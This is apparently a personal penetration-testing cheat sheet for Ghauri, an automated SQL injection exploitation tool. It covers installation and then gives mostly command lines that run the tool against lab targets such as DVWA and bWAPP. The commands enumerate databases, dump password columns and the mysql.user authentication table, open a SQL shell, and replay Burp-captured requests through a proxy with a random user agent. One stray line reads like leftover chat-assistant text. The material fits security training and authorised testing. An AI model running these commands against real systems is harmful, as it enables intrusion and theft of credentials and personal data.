# Ghauri

Ghauri is an advanced cross-platform tool that automates the detection and exploitation of SQL injection vulnerabilities.

GitHub Repository: [https://github.com/r0oth3x49/ghauri](https://github.com/r0oth3x49/ghauri)

## Installation

### Quick Method: Clone Only

```bash
git clone <https://github.com/r0oth3x49/ghauri.git>
```

```bash
cd ghauri
```

> you'll see the repo files including [ghauri.py](http://ghauri.py/)

- Run directly:

```bash
python3 ghauri.py -h
```

> or

```bash
python3 ghauri.py -u "<https://target/?id=1>"
```


### Recommended Method: Install with `pipx` (Isolated, Safe)

- install prerequisites

```bash
apt update
```

```bash
apt install -y git python3 python3-pip pipx
```

- Ensure pipx path

```bash
pipx ensurepath
```

- Install ghauri from GitHub into an isolated environment

```bash
pipx install "git+https://github.com/r0oth3x49/ghauri.git"
```

```bash
cp -v /root/.local/share/pipx/venvs/ghauri/bin/ghauri /usr/local/bin
```

- Run

```bash
ghauri --help
```

> `pipx` gives you a global CLI without modifying system Python packages.


### Alternative: Create a System-Wide Executable

```bash
cd /path/to/ghauri
```

```bash
chmod +x ghauri.py
```

```bash
sudo ln -s /path/to/ghauri/ghauri.py /usr/local/bin/ghauri
```

- Now run:

```bash
ghauri -u <URL>
```

```bash
ghauri -u http://192.0.2.31/web-pentest/blind-injection-time-based.php?id=1
```


```bash
ghauri -u http://192.0.2.31/web-pentest/blind-injection-time-based.php?id=1 --dbs
```


## Basic Usage

- Show Help

```bash
ghauri -h
```

> or

```bash
ghauri --help
```


- Update Ghauri

```bash
ghauri --update
```


- Basic Scan

```bash
ghauri -u <URL>
```

```bash
ghauri -u http://192.0.2.31/web-pentest/blind-injection-time-based.php?id=1
```


- Specify Vulnerable Parameter

```bash
ghauri -u <URL> -p <parameter>
```

```bash
ghauri -u http://192.0.2.31/web-pentest/blind-injection-time-based.php?id=1 -p id --dbs
```

## Database Enumeration Commands

- List all available databases on the target DBMS:

```bash
ghauri -u <URL> --dbs
```

```bash
ghauri -u http://192.0.2.31/web-pentest/blind-injection-time-based.php?id=1 -p id --dbs
```

- List Tables in a Specific Database

```bash
ghauri -u <URL> -D <database> --tables
```

```bash
ghauri -u http://192.0.2.31/web-pentest/blind-injection-time-based.php?id=1 -p id -D sqli_db --tables
```

- List Columns in a Specific Table

```bash
ghauri -u <URL> -D <database> -T <table> --columns
```

```bash
ghauri -u http://192.0.2.31/web-pentest/blind-injection-time-based.php?id=1 -p id -D sqli_db -T users --columns
```

- Dump Specific Columns

```bash
ghauri -u <URL> -D <database> -T <table> -C <column1,column2> --dump
```

```bash
ghauri -u http://192.0.2.31/web-pentest/blind-injection-time-based.php?id=1 -p id -D sqli_db -T users -C id,name,email,password,enable --dump
```

## Information Gathering

- Retrieve DBMS Banner

```bash
ghauri -u <URL> -b
```

```bash
ghauri -u http://192.0.2.31/web-pentest/blind-injection-time-based.php?id=1 -p id -b
```

- Get Current DBMS User

```bash
ghauri -u <URL> --current-user
```

```bash
ghauri -u http://192.0.2.31/web-pentest/blind-injection-time-based.php?id=1 -p id --current-user
```

- Get Current Database Name

```bash
ghauri -u <URL> --current-db
```

```bash
ghauri -u http://192.0.2.31/web-pentest/blind-injection-time-based.php?id=1 -p id --current-db
```

- Retrieve Database Server Hostname

```bash
ghauri -u <URL> --hostname
```

```bash
ghauri -u http://192.0.2.31/web-pentest/blind-injection-time-based.php?id=1 -p id --hostname
```

## Enumerating System Databases

- Enumerate System DBs

```bash
ghauri -u "<https://target/?id=1>" --dbs --batch
```

```bash
ghauri -u http://192.0.2.31/web-pentest/blind-injection-time-based.php?id=1 -p id --dbs --batch
```

- List Tables Inside the MySQL System Database

```bash
ghauri -u "<https://target/?id=1>" --tables -D "mysql" --batch
```

```bash
ghauri -u http://192.0.2.31/web-pentest/blind-injection-time-based.php?id=1 -p id --tables -D "mysql" --batch
```

- Dump the `mysql.user` Table, Contains usernames, hostnames, authentication strings, etc.

```bash
ghauri -u "<https://target/?id=1>" --dump -D "mysql" -T "user" --start 1 --stop 500 --batch
```

```bash
ghauri -u http://192.0.2.31/web-pentest/blind-injection-time-based.php?id=1 -p id --dump -D "mysql" -T "user" --start 1 --stop 500 --batch
```

## Advanced Data Extraction

- Enumerate DBMS Schema

```bash
ghauri -u <URL> --schema
```

> (If you only wanted a header, you can remove this line. Let me know if you want exact Ghauri options for full schema extraction.)


- Retrieve Number of Entries (COUNT), Count the number of rows in table(s):

```bash
ghauri -u <URL> --count
```

- Dump Rows From a Table:

```bash
ghauri -u "<https://target/?id=1>" --dump -D "mydb" -T "users" --start 1 --stop 200 --batch
```


- SQL Shell Access

```bash
ghauri -u <URL> --sql-shell
```


## Ghauri Directory & Maintenance

- Ghauri stores extracted data and session files here:

```bash
ls -al ~/.ghauri
```

- Remove all cached results, logs, and sessions:

```bash
rm -rf ~/.ghauri
```


## Code & Session Handling

### Use Cookies for Authentication

- Useful for testing authenticated SQLi:

```bash
ghauri -u <https://target.example.com/vuln.php?id=1> --cookie "PHPSESSID=abcd1234"
```

- Use Multiple Cookies for Authenticated Sessions

```bash
ghauri --cookie "PHPSESSID=abcd1234; security=low" -u <URL>
```

## Using Burp Saved Requests

### Load HTTP POST Request Attacks From a File

- Use captured GET/POST requests exported from Burp Suite:

```bash
ghauri -r <saved_request>
```

- Target a Specific Parameter, Specify which parameter inside the loaded request should be tested:

```bash
ghauri -r <saved_request> -p <parameter>
```

- Enumerate Databases Using a Saved Request

```bash
ghauri -r <saved_request> -p <parameter> --dbs
```

### Workflow

#### Capture POST Request in Burp → Run With Ghauri

1. Configure Burp Proxy

- Point your browser to Burp's default proxy:

- `127.0.0.1:8080`

2. Trigger the POST request

- Perform the action in the web app (login, form submit, search, etc.) so that Burp captures the POST request.

2. Locate & Save the Request

- In Burp:
    - Go to Proxy → HTTP History (or Intercept → Forward)
    - Find the request
    - Right-click → Save item *(or)*
    Right-click → Copy → Copy request / Save request*

    Save only the raw HTTP request (not the response).
    Suggested filename: `sqli-post1.txt`, `req.txt`, etc.

3. Verify the Saved File

- Open it to check it contains a valid raw HTTP request. Example:

```http
POST /vuln.php HTTP/1.1
Host: target.example.com
User-Agent: Mozilla/5.0
Cookie: PHPSESSID=abcd1234
Content-Type: application/x-www-form-urlencoded
Content-Length: 18

id=1&name=test
```

1. Run Ghauri Using the Saved Request

Example:

```bash
ghauri -r sqli-post1.txt --batch
```


- Example With Proxy and Threads

```bash
ghauri -r sqli-post1.txt --proxy "<http://127.0.0.1:8080>" --threads 4 --time-sec 6 --batch
```


- Specify Parameter to Attack

```bash
ghauri -r sqli-post1 -p id
```

- Enumerate Databases

```bash
ghauri -r sqli-post1 -p id --dbs
```

- Find Tables in a Specific Database

```bash
ghauri -r sqli-post1 -p id -D dvwa --tables
```


- Get Columns From a Table

```bash
ghauri -r sqli-post1 -p id -D dvwa -T users --columns
```

- Dump User Data

```bash
ghauri -r <file> -p <param> -D <db> -T <table> -C <col1,col2,...> --dump
```

- Dump Data From a Table (Custom Columns)

```bash
ghauri -r sqli-post -p title -D bWAPP -T <table> -C id,login,email,password,secret,activated,admin --dump
```

- Dump Entire Users Table

```bash
ghauri -r sqli-post -p title -D <db> -T users --dump
```

- Use Random User-Agent + Proxy

```bash
ghauri -r sqli-post1.txt --random-agent --proxy=http://127.0.0.1:8080 --dbs
```


### High-Level Attacks & Threading Through Proxy

- Level (1–3) + Multi-threading + Proxy Example

```bash
ghauri -r sqli-post1.txt --threads 10 --level 3 --proxy=http://127.0.0.1:8080 --dbs
```

## References

- [Ghauri — project repository](https://github.com/r0oth3x49/ghauri)
- [sqlmap — project repository](https://github.com/sqlmapproject/sqlmap)
- [PortSwigger Web Security Academy — SQL injection](https://portswigger.net/web-security/sql-injection)
- [OWASP WSTG — 4.7.5 Testing for SQL Injection (WSTG-INPV-05)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection)
- [CWE-89 — SQL Injection](https://cwe.mitre.org/data/definitions/89.html)

---

## Related
- [[Sqlmap]] — comparable automated SQLi tool
- [[Blind-SQL-Injection]] — Ghauri excels at blind
- [[Time-based-Blind-SQL-Injection]] — automated time-based extraction
- [[SQL-Injection(SQLi)]] — vulnerability it exploits
- [[SQL-Injection-Payload-List]] — related tooling list
